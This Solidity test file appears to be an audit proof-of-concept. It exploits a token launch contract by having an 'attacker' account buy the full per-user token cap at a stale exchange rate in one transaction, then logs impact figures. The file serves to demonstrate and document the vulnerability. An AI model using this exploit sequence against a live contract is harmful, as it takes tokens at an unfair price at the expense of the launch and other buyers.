// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_31_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        _setupLaunchGroup();

        _attacker(user1);
        _measureToken(address(currency));

        _attackMaxParticipation();
    }

    function _attackMaxParticipation() private {
        uint256 tokenAmount = 2000 * 10 ** launch.tokenDecimals();
        bytes32 userId = keccak256("attacker-user");
        uint256 currencyAmount = _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount);

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: keccak256("attacker-participation"),
            userId: userId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(user1);
        currency.approve(address(launch), currencyAmount);
        launch.participate(req, sig);
        vm.stopPrank();

        uint256 got = launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId);
        assertEq(got, tokenAmount, "attacker did not receive max allocation at stale rate");

        // The stale-rate purchase succeeds and the attacker captures the full
        // per-user cap in one transaction; the launch cap does not prevent it.
        _impact("tokens_acquired_at_stale_rate", tokenAmount);
        _impact("currency_paid_at_stale_rate", currencyAmount);
        _impact("attacker_currency_spent", currencyAmount);
    }
}
